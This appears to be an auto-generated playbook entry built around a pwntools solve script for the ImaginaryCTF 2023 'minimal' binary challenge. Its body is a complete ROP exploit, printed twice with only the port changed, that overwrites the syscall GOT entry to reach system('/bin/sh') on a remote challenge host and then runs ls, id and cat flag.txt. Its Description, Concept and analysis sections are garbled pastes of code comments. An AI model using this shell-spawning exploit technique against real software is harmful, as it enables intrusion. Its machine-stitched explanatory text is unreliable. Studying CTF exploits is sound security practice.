# challenge

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-502C5FFEA5CCCDD4`
> Repository: ImaginaryCTF/ImaginaryCTF-2023-Challenges
> Original path: Pwn/minimal/challenge/solve.py
> Source: https://github.com/ImaginaryCTF/ImaginaryCTF-2023-Challenges/blob/4a1b779026c3b69a71bef1c8c29eb2e9f8dbee7e/Pwn/minimal/challenge/solve.py
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `general`
**Platform:** ImaginaryCTF 2023 Challenges
**Difficulty:** 

## Description

context.log_level = 'debug' gdb.attach(conn, gdbscript="break system") 0x00000000001272e7 : pop rdi ; add rsp, 0x20 ; pop rbx ; pop rbp ; pop r12 ; ret mov rdi, rbp-0x8; read

## Concept

context.log_level = 'debug' gdb.attach(conn, gdbscript="break system") 0x00000000001272e7 : pop rdi ; add rsp, 0x20 ; pop rbx ; pop rbp ; pop r12 ; ret mov rdi, rbp-0x8; read

## Objective

Use the documented challenge script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- challenge
- binary_exploitation
- Python

## Tools

python, pwntools, gdb

## Phases

### analysis: Review the documented script

context.log_level = 'debug' gdb.attach(conn, gdbscript="break system") 0x00000000001272e7 : pop rdi ; add rsp, 0x20 ; pop rbx ; pop rbp ; pop r12 ; ret mov rdi, rbp-0x8; read

**Expected:** The script's inputs and assumptions match the target.

### exploitation: challenge

Run the documented challenge script with challenge-specific values.

```python
from pwn import *
import time

context.binary = elf = ELF("./vuln")
libc = ELF("./libc.so.6")
#context.log_level = 'debug'
#gdb.attach(conn, gdbscript="break system")

# 0x00000000001272e7 : pop rdi ; add rsp, 0x20 ; pop rbx ; pop rbp ; pop r12 ; ret

# mov rdi, rbp-0x8; read

out = []

gadget = 0x401142

payload = b'a'*0x8
payload += p64(elf.bss())
payload += p64(gadget)
out.append(payload + b"\n")

payload = p64(elf.got.syscall-0x10)
payload += p64(gadget)

add = 0x000000000040111c # add dword ptr [rbp - 0x3d], ebx ; nop ; ret

current = 0x1272e7
target = libc.sym.system

final = b''
final += p64(0x40101a)*5
final += p64(elf.sym.syscall) # pop rdi; junk junk junk junk; pop rbx; pop rbp; pop r12
final += p64(0x404898) # /bin/sh
final += p64(1)
final += p64(2)
final += p64(3)
final += p64(4)
final += p64(target-current, signed=True)
final += p64(elf.got.syscall + 0x3d)
final += p64(5)
final += p64(add)
final += p64(0x40101a)*251 # shift the stack down
final += p64(elf.sym.syscall) # gadget
final += b'/bin/sh\0'
out.append(b'a'*0x8 + payload + final + b"\n")
out.append(b"a"*0x10 + p64(elf.sym.syscall) + b'\xe7\xc2')
out.append(b"ls\n")
out.append(b"id\n")
out.append(b"cat flag.txt\n")

while True:
#  conn = process(["python3", "run.py"])
#  conn.sendlineafter(b":", str(len(out)).encode())
#  conn = process()
  conn = remote("minimal.chal.imaginaryctf.org", 42042)
#  conn = remote("localhost", 62280)
  try:
    for line in out:
      time.sleep(0.1)
#      conn.sendline(line.hex())
      conn.send(line)
    conn.stream()
  except:
    pass
```

**Expected:** The script produces the documented output or exploit result.

### exploitation: challenge

Run the documented challenge script with challenge-specific values.

```python
from pwn import *
import time

context.binary = elf = ELF("./vuln")
libc = ELF("./libc.so.6")
#context.log_level = 'debug'
#gdb.attach(conn, gdbscript="break system")

# 0x00000000001272e7 : pop rdi ; add rsp, 0x20 ; pop rbx ; pop rbp ; pop r12 ; ret

# mov rdi, rbp-0x8; read

out = []

gadget = 0x401142

payload = b'a'*0x8
payload += p64(elf.bss())
payload += p64(gadget)
out.append(payload + b"\n")

payload = p64(elf.got.syscall-0x10)
payload += p64(gadget)

add = 0x000000000040111c # add dword ptr [rbp - 0x3d], ebx ; nop ; ret

current = 0x1272e7
target = libc.sym.system

final = b''
final += p64(0x40101a)*5
final += p64(elf.sym.syscall) # pop rdi; junk junk junk junk; pop rbx; pop rbp; pop r12
final += p64(0x404898) # /bin/sh
final += p64(1)
final += p64(2)
final += p64(3)
final += p64(4)
final += p64(target-current, signed=True)
final += p64(elf.got.syscall + 0x3d)
final += p64(5)
final += p64(add)
final += p64(0x40101a)*251 # shift the stack down
final += p64(elf.sym.syscall) # gadget
final += b'/bin/sh\0'
out.append(b'a'*0x8 + payload + final + b"\n")
out.append(b"a"*0x10 + p64(elf.sym.syscall) + b'\xe7\xc2')
out.append(b"ls\n")
out.append(b"id\n")
out.append(b"cat flag.txt\n")

while True:
#  conn = process(["python3", "run.py"])
#  conn.sendlineafter(b":", str(len(out)).encode())
#  conn = process("./run.sh")
  conn = remote("minimal.chal.imaginaryctf.org", 42043)
#  conn = remote("localhost", 62280)
  try:
    for line in out:
      time.sleep(0.1)
#      conn.sendline(line.hex())
      conn.send(line)
    conn.stream()
  except:
    pass
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `ImaginaryCTF/ImaginaryCTF-2023-Challenges`
- Path: `Pwn/minimal/challenge/solve.py`
- Commit: `4a1b779026c3b69a71bef1c8c29eb2e9f8dbee7e`
- URL: https://github.com/ImaginaryCTF/ImaginaryCTF-2023-Challenges/blob/4a1b779026c3b69a71bef1c8c29eb2e9f8dbee7e/Pwn/minimal/challenge/solve.py
- Source: https://github.com/ImaginaryCTF/ImaginaryCTF-2023-Challenges/blob/4a1b779026c3b69a71bef1c8c29eb2e9f8dbee7e/Pwn/minimaler/challenge/solve.py

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
